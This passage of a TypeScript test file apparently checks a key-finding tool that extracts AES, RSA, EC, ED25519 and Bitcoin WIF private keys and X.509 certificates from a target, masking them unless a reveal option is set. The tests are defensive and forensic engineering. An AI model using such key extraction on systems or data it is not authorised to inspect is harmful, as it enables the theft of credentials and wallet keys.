  for (const t of ['AES-128', 'AES-256', 'RSA private key', 'EC private key', 'ED25519 private key', 'PEM private key', 'X.509 certificate', 'Bitcoin private key (WIF)']) assert.ok(types.includes(t), `${t}: ${types}`);
  assert.equal(types.filter((q: string) => q === 'RSA private key').length, 1, 'PKCS#1 and PKCS#8 of the same key: one finding');
  assert.equal(types.filter((q: string) => q === 'Bitcoin private key (WIF)').length, 1, 'wrong checksum left out');
  assert.equal(d.keys.find((q: any) => q.type === 'AES-128').key, '2b7e151628aed2a6abf7158809cf4f3c');
  assert.match(d.keys.find((q: any) => q.type === 'AES-256').order, /reversed/);
  assert.match(d.keys.find((q: any) => q.type === 'X.509 certificate').subject, /Opsis Test Certificate/);
  const masked = await data('find_keys', { target: f, aes: true });
  assert.ok(!JSON.stringify(masked).includes('2b7e151628aed2a6abf7158809cf4f3c'), 'masked without reveal');
});

test('version: a single source, matching package.json, shown by status', async () => {
  assert.equal(VERSION, JSON.parse(readFileSync(join(ROOT, 'package.json'), 'utf8')).version);
  assert.equal((await data('status')).version, VERSION);
});
